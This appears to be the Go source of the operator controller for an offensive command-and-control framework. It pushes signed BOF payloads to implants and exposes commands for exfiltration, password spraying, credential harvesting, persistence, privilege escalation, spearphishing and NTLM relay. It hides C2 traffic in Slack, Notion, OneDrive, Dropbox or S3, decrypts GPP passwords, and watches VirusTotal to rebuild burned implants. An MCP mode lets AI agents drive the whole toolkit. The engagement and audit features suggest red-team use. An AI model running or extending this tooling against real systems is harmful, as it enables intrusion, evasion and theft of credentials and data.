package main

import (
	"bufio"
	"context"
	"crypto/ed25519"
	crand "crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/attack"
	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/banner"
	"internal/sync-mesh/pkg/bluecheck"
	"internal/sync-mesh/pkg/bof"
	"internal/sync-mesh/pkg/bof/armory"
	"internal/sync-mesh/pkg/engagement"
	"internal/sync-mesh/pkg/ipc"
	"internal/sync-mesh/pkg/lots"
	mcpserver "internal/sync-mesh/pkg/mcp"
	"internal/sync-mesh/pkg/recon"
	"internal/sync-mesh/pkg/recon/bloodhound"
	"internal/sync-mesh/pkg/signing"
	"internal/sync-mesh/pkg/store"
	"internal/sync-mesh/pkg/tui"
	"internal/sync-mesh/pkg/tunnel"
	"internal/sync-mesh/pkg/xfer"

	"github.com/peterh/liner"
)

var (
	client           *ipc.ControllerClient
	selectedPeer     string
	peerList         []string
	peerCount        int
	mu               sync.RWMutex
	graphServer      net.Listener // graph web server
	auditLog         *audit.Logger
	operatorName     string             // this operator's display handle (from the daemon's --op-name); stamped onto notes/audit for multi-operator attribution. Free-form label, never a secret.
	activeEngagement string             // name of the -engagement in use ("" = ad-hoc audit); gates the GUI report export
	blueCheck        *bluecheck.Monitor // rascal-hash / VirusTotal burn monitor (BlueCheck)
	engStore         *store.Store       // per-engagement encrypted SQLite DB (nil = none open / nosqlite build)
	iwaSession       *tunnel.IWASession
	armoryIndex      *armory.Index
	armoryConfig     *armory.ArmoryConfigFile
	privateArmory    *armory.PrivateRepo // operator-managed private BOF repo (Module P.9)
	privateArmorySrv *armory.Server      // running Private Armory Server, if any

	// xferLedger records which BOF objects this controller transferred to which
	// peer this session (cached via armory push / re-sent via ad-hoc bof), so the
	// `cache` command can report per-peer transfer state. See pkg/xfer.
	xferLedger = xfer.NewLedger()

	// operatorSignKeyB64 is the operator's Ed25519 private key (base64), resolved
	// once at startup from -key/--key-file/$APP_SYNC_KEY. When set, BOFs pushed to
	// peers are wrapped in a signed envelope the rascal verifies before execution
	// (Module S.6). Kept in memory only; never logged or echoed.
	operatorSignKeyB64 string

	peerNotes = map[string]string{} // operator annotations per peer ID (in-memory, controller-side)
	loudOps   []string              // OpSec-relevant loud actions taken this session (for stealth-status)

	// socksActivePort / socksActiveRoute are BEST-EFFORT bookkeeping of the SOCKS5
	// proxy the operator last started via this controller's `socks` command
	// (port + a short route description like "peer-abc → peer-def"). They gate the
	// external-tool runner (controller/external.go). The proxy itself runs on the
	// operator's LOCAL rascal, not here, so this is NOT a liveness probe — it only
	// reflects the last `socks start`/`socks stop` THIS controller issued. Guarded
	// by mu.
	socksActivePort  string
	socksActiveRoute string

	// Cache for connect enumeration (index-based connect)
	connectPeerCache []struct {
		ID        string   `json:"id"`
		Addrs     []string `json:"addrs"`
		Connected bool     `json:"connected"`
	}
)

var globalCommands = []string{
	"sign", "operator", "op", "use", "peers", "radar", "id",
	"connect", "addrs", "graph", "deaddrop-encode", "rotate-psk", "lots", "hook", "teams", "teams-setup", "teams-inject", "morph-sign", "gpp-decrypt", "proxylib",
	"socks", "forward", "proxy-env", "proxy-config", "krb5-config",
	"nxc", "netexec", "gopacket", "gp", "crackmapexec", "cme",
	"crackcoon", "tdc",
	"armory", "iwa",
	"cache", "transfers",
	"notes", "stealth-status", "queue", "eng-sync", "eng-adopt",
	"bluecheck", "bc", "canary",
	"audit", "finding", "findings", "plan", "client", "report-finding", "rf", "migrate",
	"loginclone",
	"clear", "cls", "help", "quit", "exit",
}
var peerCommands = []string{
	"info", "hash", "ps", "env",
	"ls", "cd", "pwd", "mkdir",
	"upload", "download",
	"scan", "discover", "netshare-search", "smb", "vmloot", "validate", "deploy", "harvest", "security", "tcc", "dylibscan", "dllhunt", "gatekeeper", "spray", "recon", "netintel", "ringreaper", "privesc", "getsystem", "intercept", "proxy", "logtap", "cloud", "ldap", "winrm", "wql", "run", "persist", "bootstage", "socks",
	"relayscan", "relay", "spearphish", "outlook-send", "exfil", "clipboard",
	"rly",
	"nxc", "netexec", "gopacket", "gp", "crackmapexec", "cme",
	"bof", "busybof", "armory", "vncbof", "sleepmask",
	"bof-preload", "bof-run", "bof-list", "bof-flush",
	"morph", "retime", "reident",
	"bf-cat", "bf-ls", "bf-ps", "bf-id", "bf-whoami", "bf-uname", "bf-env", "bf-pwd",
	"bf-ifconfig", "bf-netstat", "bf-ss", "bf-ip", "bf-arp", "bf-mount", "bf-df",
	"bf-find", "bf-grep", "bf-head", "bf-tail", "bf-wc",
	"bf-chmod", "bf-chown", "bf-cp", "bf-mv", "bf-rm", "bf-mkdir", "bf-rmdir",
	"bf-ln", "bf-touch", "bf-stat",
	"bf-kill", "bf-nslookup", "bf-ping",
	"bf-wget", "bf-curl", "bf-nc",
	"bf-ssh-keygen", "bf-crontab", "bf-uptime", "bf-dmesg", "bf-lsmod", "bf-lsof",
	"bf-strings", "bf-xxd", "bf-base64",
	"bf-md5sum", "bf-sha256sum",
	"bf-tee", "bf-sort", "bf-uniq", "bf-cut", "bf-tr", "bf-sed", "bf-awk",
	"bf-tar", "bf-gzip",
	"tunnel", "kill", "purge", "background", "back",
	"notes", "stealth-status", "queue",
	"help", "clear", "cls",
}

// vncbofOSArch maps a vncbof platform token to (os, arch) for vncbof.Object.
// vncbofOSArch maps a UI platform token to (os, arch) for vncbof.Object.
//
// AN UNKNOWN TOKEN IS PASSED THROUGH, NOT RELABELLED. The default used to return
// ("linux", "x64"), so a darwin peer was silently turned into a Linux one and
// handed an ELF object; the operator then saw a Mach-O parse error from the
// loader and had no way to tell that macOS simply has no VNC BOF. Returning the
// token unchanged lets Object() refuse it by its real name.
func vncbofOSArch(tok string) (string, string) {
	switch tok {
	case "windows", "win":
		return "windows", "x64"
	case "linux-arm64", "arm64":
		return "linux", "arm64"
	case "linux", "":
		return "linux", "x64"
	default:
		return tok, "x64"
	}
}

// resolveKey loads the operator Ed25519 private key from a key file or from
// $APP_SYNC_KEY. There is deliberately no --key flag: passing a private key on
// argv exposes it via `ps` / process listings / EDR telemetry.
func resolveKey(keyFileFlag string) string {
	if keyFileFlag != "" {
		data, err := os.ReadFile(keyFileFlag)
		if err != nil {
			fmt.Fprintf(os.Stderr, "Failed to read key file %q: %v\n", keyFileFlag, err)
			os.Exit(1)
		}
		return strings.TrimSpace(string(data))
	}
	if v := os.Getenv("APP_SYNC_KEY"); v != "" {
		return v
	}
	return ""
}

// autoSignIn signs the operator in at startup from the key that -key-file /
// $APP_SYNC_KEY already supplied. Returns a line to print and whether it
// worked; an empty line means there was no key and nothing was attempted.
//
// WHY THIS EXISTS. The web console's signed-in state is the RASCAL's, not the
// browser's — /api/auth-status asks the daemon whether it holds an operator
// key. One `sign` here therefore brings the console up already authenticated,
// which is what the live-mesh demo achieved by typing the command into the
// REPL. -mcp already did exactly this; interactive mode did not, so the same
// flag meant "sign in" in one mode and "only wrap BOF pushes" in the other.
//
// THE REPLY IS WHAT DECIDES, NOT THE ERROR. The daemon answers "signed" on
// success and a VALIDATION MESSAGE on a malformed or wrong-length key — over a
// working socket, so err is nil in both cases. A caller that reads "no error"
// as "logged in" prints a login that did not happen, and the operator finds out
// later, from an OpSec-gated action that silently does nothing.
//
// A failure here is reported and then ignored on purpose: the REPL and the web
// sign-in are both still there. Only -mcp exits, because it has no operator to
// fall back on.
func autoSignIn(send func(string, ...string) (string, error), key string) (string, bool) {
	if strings.TrimSpace(key) == "" {
		return "", false
	}
	reply, err := send("sign", key)
	if err != nil {
		return "auto sign-in failed: " + err.Error(), false
	}
	if reply = strings.TrimSpace(reply); reply != "signed" {
		return "auto sign-in refused: " + reply, false
	}
	return "Signed in with the supplied operator key", true
}

// maybeSignBOF wraps a BOF in an operator-signed envelope (Module S.6) when a
// signing key is configured, so a verify-before-execute rascal accepts it. With
// no key it returns the data unchanged (signed=false) — unsigned engagements
// keep working against non-strict rascals. A malformed key is treated as "no
// key" rather than aborting the push.
func maybeSignBOF(data []byte) (out []byte, signed bool) {
	if operatorSignKeyB64 == "" {
		return data, false
	}
	priv, err := base64.StdEncoding.DecodeString(operatorSignKeyB64)
	if err != nil || len(priv) != ed25519.PrivateKeySize {
		return data, false
	}
	sealed, err := bof.SealSigned(data, ed25519.PrivateKey(priv))
	if err != nil {
		return data, false
	}
	return sealed, true
}

// parseCacheID extracts the rascal-confirmed cache id from a bof-preload/armory
// push response of the form "cached <n> bytes as <id> (signed|unsigned)". It
// returns "" if no id is present (e.g. an error string), so the caller can skip
// ledgering unconfirmed transfers.
func parseCacheID(resp string) string {
	fields := strings.Fields(resp)
	for i, f := range fields {
		if f == "as" && i+1 < len(fields) {
			return fields[i+1]
		}
	}
	return ""
}

// defaultAuditPath resolves the operator audit log to a location OUTSIDE the
// repository/working tree. The previous relative default ("audit.jsonl") wrote
// into the repo root, where real sign-in events and timestamps were then
// committed (blueprint M12). We prefer the user config dir so the log persists
// for the operator without ever landing in a tracked path; on failure we fall
// back to the OS temp dir rather than the CWD.
func defaultAuditPath() string {
	if dir, err := os.UserConfigDir(); err == nil && dir != "" {
		return filepath.Join(dir, "raccoons-den", "audit.jsonl")
	}
	return filepath.Join(os.TempDir(), "raccoons-den-audit.jsonl")
}

func main() {
	mcpMode := flag.Bool("mcp", false, "Run as MCP stdio server for AI agent integration")
	keyFileFlag := flag.String("key-file", "", "Path to file containing the Ed25519 private key (base64); or set $APP_SYNC_KEY")
	auditPath := flag.String("audit", defaultAuditPath(), "Operator audit log path (empty to disable)")
	engagementFlag := flag.String("engagement", "", "Route the audit log into engagement <name>'s isolated audit/ dir (overrides -audit)")
	graphFlag := flag.Bool("graph", false, "Auto-start web UI on launch")
	flag.Parse()

	// -engagement routes the audit log into the named engagement's isolated
	// audit/audit.jsonl, so per-operation activity stays scoped for reporting.
	// It refuses an unknown or closed engagement rather than logging elsewhere.
	if *engagementFlag != "" {
		cfg, err := engagement.Open(*engagementFlag)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[✗] -engagement: %v\n", err)
			os.Exit(1)
		}
		if cfg.Status == engagement.StatusClosed {
			fmt.Fprintf(os.Stderr, "[✗] -engagement: %q is closed; reopen or pick another\n", *engagementFlag)
			os.Exit(1)
		}
		ap, err := engagement.AuditPath(*engagementFlag)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[✗] -engagement: %v\n", err)
			os.Exit(1)
		}
		*auditPath = ap
		activeEngagement = *engagementFlag
		fmt.Printf("[*] auditing into engagement %q (%s)\n", *engagementFlag, ap)
	}

	if *auditPath != "" {
		// Auto-tag every logged command with the MITRE ATT&CK technique(s) it
		// exercises, so the operator log doubles as a TTP record.
		audit.TechniqueMapper = attack.IDs

		var err error
		auditLog, err = audit.New(*auditPath)
		if err != nil {
			fmt.Fprintf(os.Stderr, "Warning: audit log unavailable: %v\n", err)
		} else {
			defer auditLog.Close()
			auditLog.Log(audit.EventSessionStart, "", "", "")
		}
	}

	// Ride profiles, and browsers, a previous controller left behind when it
	// died: they hold a target's cookies and nothing else can end them.
	for _, line := range riderSweepStale(activeEngagement) {
		fmt.Printf("[*] rider: %s\n", line)
	}

	var err error
	client, err = ipc.NewControllerClient()
	if err != nil {
		fmt.Println(tui.Err("No running rascal found"))
		os.Exit(1)
	}
	defer client.Close()

	// Wire the persistence lifecycle (pkg/persist) to this mesh client,
	// once, before anything could dispatch through it (persist.Register's
	// own doc: the registry is an unsynchronised package-level map meant
	// to be written once at start-up, never read back out).
	registerPersistExecutors(client)

	// Learn this daemon's operator handle once (from its --op-name) and stamp it
	// onto audit-log entries and journal notes so a multi-operator engagement can
	// tell who did what. Best-effort: an empty/failed reply leaves attribution off
	// (omitempty), which is exactly right for a lone or unnamed operator.
	if h, err := client.Send("op-name"); err == nil {
		operatorName = strings.TrimSpace(h)
		audit.Operator = operatorName
	}

	// Resolve the operator signing key once, so `armory push`/`armory exec` can
	// wrap BOFs in a signed envelope for verify-before-execute rascals (S.6).
	operatorSignKeyB64 = resolveKey(*keyFileFlag)

	// And sign in with it, so the console comes up authenticated.
	if msg, ok := autoSignIn(client.Send, operatorSignKeyB64); msg != "" {
		if ok {
			fmt.Println(tui.Ok(msg))
		} else {
			fmt.Println(tui.Err(msg))
		}
	}

	// No operator key is baked into source anymore (the old default was burned).
	// Warn if this build has none: signature-verifying paths (e.g. morph verify)
	// are fail-closed, and strict rascals will reject anything this controller
	// pushes unless a signing key is supplied via --key-file / $APP_SYNC_KEY.
	if !signing.Configured() {
		fmt.Fprintln(os.Stderr, "[!] no operator public key baked in — signature verification is fail-closed; bake one via -ldflags -X ...signing.publicKeyB64=<b64>")
	}

	if *mcpMode {
		key := resolveKey(*keyFileFlag)
		if key != "" {
			if _, err := client.Send("sign", key); err != nil {
				fmt.Fprintf(os.Stderr, "Failed to sign in: %v\n", err)
				os.Exit(1)
			}
		}
		srv := mcpserver.New(client)
		if err := srv.Run(context.Background()); err != nil {
			fmt.Fprintf(os.Stderr, "MCP server error: %v\n", err)
			os.Exit(1)
		}
		return
	}

	banner.Print()

	armoryIndex = armory.NewIndex()
	armoryIndex.AddProvider(armory.NewEmbeddedProvider())
	// Curated reference catalog (Browser Attacks category and friends): metadata
	// only, no bytes — operator supplies the compiled object into ~/.raccoons/bofs.
	armoryIndex.AddProvider(armory.NewCatalogProvider())
	homeDir, _ := os.UserHomeDir()
	if homeDir != "" {
		raccoonDir := filepath.Join(homeDir, ".raccoons")
		armoryIndex.AddProvider(armory.NewLocalProvider(filepath.Join(raccoonDir, "bofs")))

		// Private Armory (Module P.9): operator-managed, optionally-signed BOFs.
		// Registered as a provider so `armory list/info/exec` see private BOFs
		// alongside embedded/remote sources. An absent index yields an empty repo.
		if pr, err := armory.OpenPrivateRepo(filepath.Join(raccoonDir, "armory")); err == nil {
			privateArmory = pr
			armoryIndex.AddProvider(pr)
		}

		// Load legacy file-based providers (backwards compat)
		sliverIdx := filepath.Join(raccoonDir, "armory", "sliver-index.json")
		armoryIndex.AddProvider(armory.NewSliverProvider(sliverIdx, filepath.Join(raccoonDir, "armory", "cache")))
		tsManifest := filepath.Join(raccoonDir, "armory", "trustedsec.json")
		armoryIndex.AddProvider(armory.NewTrustedSecProvider(tsManifest))

		// Load remote armories from config (includes default Sliver armory)
		armoryConfig = armory.LoadConfig(raccoonDir)
		cacheDir := filepath.Join(raccoonDir, "armory", "remote")
		for _, src := range armoryConfig.EnabledSources() {
			armoryIndex.AddProvider(armory.NewRemoteProvider(src, cacheDir))
		}

		// BlueCheck: monitor rascal binary hashes and periodically look them up on
		// VirusTotal (lookup-only, never upload). Runs regardless of the config's
		// Enabled flag; the loop no-ops until enabled from the web UI.
		blueCheck = bluecheck.New(raccoonDir, auditLog)
		// Opt-in, fail-closed on-burn auto-repair (rebuild / morph-push). Does
		// nothing unless the operator sets OnBurn=rebuild|morph AND provisions a
		// rebuild spec (+ MORPH_SIGN_KEY for the push); otherwise it degrades to
		// notify. See controller/bluecheck.go.
		blueCheck.SetBurnHandler(autoBurnHandler)
		blueCheck.Start()
		defer blueCheck.Stop()
	}
	// If launched with -engagement, wire the per-engagement side state (BlueCheck
	// dir, persisted peer-notes, command queue). Audit is already routed above.
	wireAuditSink()           // mirror ongoing audit entries into the store
	wireStoreReportEnricher() // fold store client/findings/phases into reports
	initEngagementState()
	defer closeEngagementStore(false) // flush + close the engagement store on exit
	armoryIndex.Refresh()

	// Get initial peer list
	refreshPeers()

	// Listen for async messages and events
	go handleAsyncMessages()
	go handleEvents()

	fmt.Println(tui.Ok("Connected to rascal"))
	fmt.Printf("  %sType %shelp%s for commands, %sTAB%s for completion%s\n", tui.Gray, tui.BrightWhite, tui.Gray, tui.BrightWhite, tui.Gray, tui.Reset)
	fmt.Println()

	if *graphFlag {
		graphOn()
	}

	// Try liner for rich terminal (tab completion, history).
	// Fall back to plain stdin if liner can't get a console handle.
	line := liner.NewLiner()
	line.SetCtrlCAborts(true)
	line.SetCompleter(func(input string) []string {
		return complete(input)
	})

	// Probe: if the first Prompt call fails immediately, switch to fallback
	prompt := getPromptPlain()
	firstInput, firstErr := line.Prompt(prompt)
	if firstErr != nil && firstErr != liner.ErrPromptAborted {
		line.Close()
		runFallbackREPL()
		return
	}

	// Process the first input if we got one
	if firstErr == nil {
		firstInput = strings.TrimSpace(firstInput)
		if firstInput != "" {
			line.AppendHistory(firstInput)
			execute(firstInput)
		}
	}

	defer line.Close()
	for {
		prompt := getPromptPlain()
		input, err := line.Prompt(prompt)
		if err != nil {
			if err == liner.ErrPromptAborted {
				continue
			}
			break
		}

		input = strings.TrimSpace(input)
		if input == "" {
			continue
		}

		line.AppendHistory(input)
		execute(input)
	}
}

func runFallbackREPL() {
	fmt.Printf("  %s(using basic input mode)%s\n\n", tui.Gray, tui.Reset)
	scanner := bufio.NewScanner(os.Stdin)
	for {
		fmt.Print(getPrompt())
		if !scanner.Scan() {
			break
		}
		input := strings.TrimSpace(scanner.Text())
		if input == "" {
			continue
		}
		execute(input)
	}
}

func getPrompt() string {
	mu.RLock()
	defer mu.RUnlock()

	if selectedPeer != "" {
		short := selectedPeer
		if len(short) > 16 {
			short = short[:16]
		}
		return fmt.Sprintf("%s[%s%s%s]%s> ", tui.Gray, tui.BrightCyan, short, tui.Gray, tui.Reset)
	}
	return fmt.Sprintf("%s[%s%d peers%s]%s> ", tui.Gray, tui.Green, peerCount, tui.Gray, tui.Reset)
}

// getPromptPlain is getPrompt with the colour removed, for the `liner` REPL.
//
// This is not cosmetic. liner's PromptWithSuggestion scans the prompt for unicode.C and
// returns ErrInvalidPrompt if it finds one — and an ANSI escape begins with ESC (U+001B,
// category Cc). The coloured prompt therefore failed on the FIRST call, the probe above
// treated that as "no console" and dropped to runFallbackREPL, and the terminal silently
// lost TAB completion, command history and the arrow keys. Every operator, always; the
// `liner` dependency and all of complete() were dead code in practice.
//
// Honest cost: the liner prompt is monochrome. liner offers no bracketed-escape form (the
// readline \001…\002 trick uses control characters too, which it rejects for the same
// reason), and an empty prompt with the colour printed separately breaks its cursor
// arithmetic on every redraw. Completion + history is worth more than a coloured prompt.
// The fallback REPL, which prints its own prompt and has neither, keeps the colour.
func getPromptPlain() string { return stripANSI(getPrompt()) }

func complete(input string) []string {
	// Whether the operator is still typing the last word, or has finished it with a space,
	// has to be decided BEFORE trimming. Every check below used to ask the already-trimmed
	// copy for a trailing space, so none of them could ever be true: `socks ` + Tab never
	// reached the subcommand branch, and a finished command re-completed to itself.
	typing := input == strings.TrimRight(input, " \t")
	input = strings.TrimSpace(input)
	words := strings.Fields(input)

	mu.RLock()
	selected := selectedPeer
	mu.RUnlock()

	// Complete commands (first word)
	if len(words) == 0 || (len(words) == 1 && typing) {
		prefix := ""
		if len(words) == 1 {
			prefix = words[0]
		}
		var matches []string

		cmds := globalCommands
		if selected != "" {
			cmds = peerCommands
		}

		for _, cmd := range cmds {
			if strings.HasPrefix(cmd, prefix) {
				matches = append(matches, cmd)
			}
		}
		return matches
	}

	cmd := words[0]

	// Subcommand completion table — see subcommandTable.
	subcommands := subcommandTable

	// Subcommand completion (second word)
	if len(words) == 1 && !typing || (len(words) == 2 && typing) {
		if subs, ok := subcommands[cmd]; ok {
			prefix := ""
			if len(words) == 2 {
				prefix = words[1]
			}
			var matches []string
			for _, sub := range subs {
				if strings.HasPrefix(sub, prefix) {
					matches = append(matches, cmd+" "+sub)
				}
			}
			return matches
		}
	}

	// Flags, for any command that documents them (derived from cmdhelp.go — see
	// complete_flags.go). Checked before the per-command cases below so that every
	// documented command gets flag completion, instead of only the one that happened to
	// have a hardcoded list.
	if typing && strings.HasPrefix(words[len(words)-1], "-") {
		if m := completeFlag(input, words); len(m) > 0 {
			return m
		}
	}

	// Complete peer IDs for 'use'
	if cmd == "use" {
		mu.RLock()
		peers := peerList
		mu.RUnlock()

		prefix := ""
		if len(words) >= 2 && typing {
			prefix = words[len(words)-1]
		}

		var matches []string
		for _, p := range peers {
			if strings.HasPrefix(p, prefix) || strings.Contains(p, prefix) {
				matches = append(matches, "use "+p)
			}
		}
		return matches
	}

	// Complete BOF names for armory subcommands that take a name
	if cmd == "armory" && len(words) >= 2 {
		sub := words[1]
		nameSubcmds := map[string]bool{"info": true, "exec": true, "push": true, "install": true, "remove": true}
		if nameSubcmds[sub] {
			prefix := ""
			if len(words) == 3 && typing {
				prefix = words[2]
			} else if len(words) == 2 && !typing {
				prefix = ""
			} else {
				return nil
			}

			if sub == "remove" {
				// Complete armory source names
				if armoryConfig != nil {
					var matches []string
					for _, s := range armoryConfig.Sources {
						if strings.HasPrefix(s.Name, prefix) {
							matches = append(matches, cmd+" "+sub+" "+s.Name)
						}
					}
					return matches
				}
				return nil
			}

			// Complete BOF names from armory index
			if armoryIndex != nil {
				entries := armoryIndex.List("", "")
				seen := make(map[string]bool)
				var matches []string
				for _, e := range entries {
					if seen[e.Name] {
						continue
					}
					seen[e.Name] = true
					if strings.HasPrefix(e.Name, prefix) {
						matches = append(matches, cmd+" "+sub+" "+e.Name)
					}
				}
				return matches
			}
		}
	}

	// Complete bf-* tool names
	if strings.HasPrefix(cmd, "bf-") && len(words) == 1 && typing {
		// Already handled by first-word completion if bf-* is in command lists
		return nil
	}

	// Complete socks start: the exit peer (positional). Flags come from cmdhelp.go above.
	if cmd == "socks" && len(words) >= 2 && words[1] == "start" {
		mu.RLock()
		peers := peerList
		mu.RUnlock()

		prefix := ""
		if len(words) >= 3 && typing {
			prefix = words[len(words)-1]
		}
		// Flags are handled generically above, from cmdhelp.go. The hardcoded six-flag
		// list that used to live here was a copy with no reason to stay current.
		if strings.HasPrefix(prefix, "-") {
			return nil
		}

		var matches []string
		for _, p := range peers {
			if strings.HasPrefix(p, prefix) || strings.Contains(p, prefix) {
				matches = append(matches, strings.Join(words[:len(words)-1], " ")+" "+p)
			}
		}
		if len(matches) > 0 {
			return matches
		}
	}

	return nil
}

// recordLoudOp appends an OpSec-relevant loud action to the session log that
// stealth-status surfaces. Safe for concurrent use.
func recordLoudOp(desc string) {
	mu.Lock()
	loudOps = append(loudOps, desc)
	mu.Unlock()
}

// notesReport renders the peer-annotation view. With a peer selected it shows
// that peer's note; otherwise it lists all annotated peers. Controller-side and
// in-memory only — notes never touch the agent or the wire.
func notesReport(peer string) string {
	mu.RLock()
	defer mu.RUnlock()
	if peer != "" {
		note := peerNotes[peer]
		if note == "" {
			return "No note for " + peer + ". Set one with: notes <text>"
		}
		return "Note for " + peer + ":\n  " + note
	}
	if len(peerNotes) == 0 {
		return "No peer notes yet. Select a peer with 'use <id>' and run 'notes <text>'."
	}
	var b strings.Builder
	b.WriteString("Peer notes (" + strconv.Itoa(len(peerNotes)) + "):\n")
	// Stable output ordering for a predictable display and testability.
	ids := make([]string, 0, len(peerNotes))
	for id := range peerNotes {
		ids = append(ids, id)
	}
	sort.Strings(ids)
	for _, id := range ids {
		b.WriteString("  " + id + "  →  " + peerNotes[id] + "\n")
	}
	return strings.TrimRight(b.String(), "\n")
}

// setPeerNote sets (or, with empty text, clears) the annotation for a peer, and
// persists the notes into the active engagement (if any) so they survive a
// controller restart mid-engagement.
func setPeerNote(peer, text string) string {
	mu.Lock()
	if text == "" {
		delete(peerNotes, peer)
	} else {
		peerNotes[peer] = text
	}
	name := activeEngagement
	var snap map[string]string
	if name != "" {
		snap = make(map[string]string, len(peerNotes))
		for k, v := range peerNotes {
			snap[k] = v
		}
	}
	mu.Unlock()

	if name != "" {
		_ = writePeerNotes(name, snap) // best-effort; note is already in memory
	}
	if text == "" {
		return "Note cleared for " + peer
	}
	return "Note saved for " + peer
}

// stealthStatusReport aggregates the OpSec posture the *controller* can actually
// observe into a short report plus a coarse 0–100 score. It deliberately scopes
// itself to operator-side surface (graph UI exposure, audit artifact, loud
// actions taken this session, dead-drop sealing availability) and states plainly
// that per-agent evasion (Module T profile, TLS-mimic/obfs, TTL) is NOT visible
// from here — so the score is never mistaken for a whole-mesh guarantee.
func stealthStatusReport() (string, int) {
	mu.RLock()
	gs := graphServer
	al := auditLog
	loud := append([]string(nil), loudOps...)
	pc := peerCount
	mu.RUnlock()

	score := 100
	var lines []string
	add := func(icon, text string) { lines = append(lines, "  "+icon+" "+text) }

	// Graph UI exposure — the one network surface the controller owns.
	switch {
	case gs == nil:
		add("✓", "Graph UI: not running")
	default:
		addr := gs.Addr().String()
		host := addr
		if h, _, err := net.SplitHostPort(addr); err == nil {
			host = h
		}
		if ip := net.ParseIP(host); ip != nil && ip.IsLoopback() {
			add("✓", "Graph UI: bound to loopback ("+addr+")")
		} else {
			add("⚠", "Graph UI: exposed on "+addr+" — reachable off-host")
			score -= 35
		}
	}

	// Audit log — accountability, but an artifact on the operator host.
	if al != nil {
		add("ℹ", "Audit log: active (operator-host artifact; logs command metadata only)")
	} else {
		add("✓", "Audit log: disabled")
	}

	// Dead-drop sealing availability (Module B) — informational.
	if os.Getenv("MESH_PSK") != "" {
		add("ℹ", "Dead-drop sealing: MESH_PSK exported (deaddrop-encode available)")
	} else {
		add("ℹ", "Dead-drop sealing: MESH_PSK not set")
	}

	// BOF signing (Module S.6) — whether pushed BOFs can be signed for
	// verify-before-execute rascals.
	if operatorSignKeyB64 != "" {
		add("✓", "BOF signing: operator key loaded (armory exec/push wrap BOFs in a signed envelope)")
	} else {
		add("ℹ", "BOF signing: no operator key (--key-file/$APP_SYNC_KEY) — pushed BOFs are unsigned; strict rascals will reject them")
	}

	// Loud actions taken this session.
	if len(loud) == 0 {
		add("✓", "Loud actions this session: none")
	} else {
		penalty := len(loud) * 10
		if penalty > 40 {
			penalty = 40
		}
		score -= penalty
		add("⚠", "Loud actions this session: "+strconv.Itoa(len(loud)))
		for _, op := range loud {
			lines = append(lines, "      - "+op)
		}
	}

	add("ℹ", "Mesh peers known: "+strconv.Itoa(pc))

	rating := "GOOD"
	switch {
	case score < 60:
		rating = "LOUD"
	case score < 85:
		rating = "FAIR"
	}

	var b strings.Builder
	b.WriteString("OpSec posture (operator-side): " + rating + " (" + strconv.Itoa(score) + "/100)\n")
	b.WriteString(strings.Join(lines, "\n"))
	b.WriteString("\n  note: per-agent evasion (Module T profile, TLS-mimic/obfs, TTL) is set on the")
	b.WriteString("\n  rascal and is not visible from the controller — this score covers operator surface only.")
	return b.String(), score
}

// lotsBackendFor builds a Living-off-Trusted-Sites backend (blueprint Module E)
// from an operator-supplied kind/resource and a token taken from the
// environment. For msgraph, resource is the OneDrive app-subfolder ("-" = default).
func lotsBackendFor(kind, resource, token string) (lots.Backend, error) {
	switch kind {
	case "slack":
		return lots.NewSlackBackend(token, resource), nil
	case "sheets":
		return lots.NewSheetsBackend(token, resource), nil
	case "notion":
		return lots.NewNotionBackend(token, resource), nil
	case "msgraph":
		b := lots.NewMSGraphBackend(token)
		if resource != "" && resource != "-" {
			b.Folder = resource
		}
		return b, nil
	case "dropbox":
		b := lots.NewDropboxBackend(token)
		if resource != "" && resource != "-" {
			b.Folder = resource
		}
		return b, nil
	case "s3":
		// token env carries "ACCESS_KEY:SECRET_KEY"; resource is "region/bucket[/prefix]".
		access, secret, ok := strings.Cut(token, ":")
		if !ok || access == "" || secret == "" {
			return nil, fmt.Errorf("s3 requires $LOTS_TOKEN in the form ACCESS_KEY:SECRET_KEY")
		}
		region, rest, _ := strings.Cut(resource, "/")
		bucket, prefix, _ := strings.Cut(rest, "/")
		if region == "" || bucket == "" {
			return nil, fmt.Errorf("s3 resource must be region/bucket[/prefix]")
		}
		b := lots.NewS3Backend(access, secret, region, bucket)
		if prefix != "" {
			b.Prefix = strings.TrimSuffix(prefix, "/") + "/"
		}
		return b, nil
	default:
		return nil, fmt.Errorf("unknown backend %q (want slack|sheets|notion|msgraph|dropbox|s3)", kind)
	}
}

// randCmdID returns a short random command id for correlating LoTS results.
func randCmdID() string {
	var b [6]byte
	if _, err := crand.Read(b[:]); err != nil {
		return "cmd"
	}
	return hex.EncodeToString(b[:])
}

// runGPPDecrypt reverses a GPP cpassword blob, or parses a downloaded GPP XML
// file (Groups/Services/ScheduledTasks/…), entirely offline on the operator
// host (offline-decrypt OpSec default).
func runGPPDecrypt(args []string) (string, error) {
	if len(args) == 0 {
		return "", fmt.Errorf("usage: gpp-decrypt <cpassword> | gpp-decrypt -file <groups.xml>")
	}
	if args[0] == "-file" {
		if len(args) < 2 {
			return "", fmt.Errorf("usage: gpp-decrypt -file <groups.xml>")
		}
		data, err := os.ReadFile(args[1])
		if err != nil {
			return "", err
		}
		findings, err := recon.ParseGPPXML(data)
		if err != nil {
			return "", err
		}
		if len(findings) == 0 {
			return "no cpassword entries found in " + args[1], nil
		}
		var b strings.Builder
		fmt.Fprintf(&b, "%d GPP credential(s) recovered from %s:\n", len(findings), args[1])
		for _, f := range findings {
			user := f.Username
			if user == "" {
				user = "(no account name)"
			}
			if f.Password != "" {
				fmt.Fprintf(&b, "  %-32s  %s\n", user, f.Password)
			} else {
				fmt.Fprintf(&b, "  %-32s  <decrypt failed> cpassword=%s\n", user, f.Cpassword)
			}
		}
		return b.String(), nil
	}
	pw, err := recon.DecryptCpassword(args[0])
	if err != nil {
		return "", err
	}
	return pw, nil
}

// runBloodHoundConvert is the operator-LOCAL `bloodhound convert` subcommand:
// offline conversion of a raw collection JSON (produced by `bloodhound ... --raw`)
// into a BloodHound CE ingest .zip — bofhound's `-i logs -o dir` parity. Purely
// local: it never touches the mesh or any host. args are the tokens AFTER
// `convert` (i.e. "<collection.json> [--out PATH]").
func runBloodHoundConvert(args []string) (string, error) {
	if len(args) < 1 {
		return "", fmt.Errorf("usage: bloodhound convert <collection.json> [--out PATH]")
	}
	inPath := args[0]
	outPath := ""
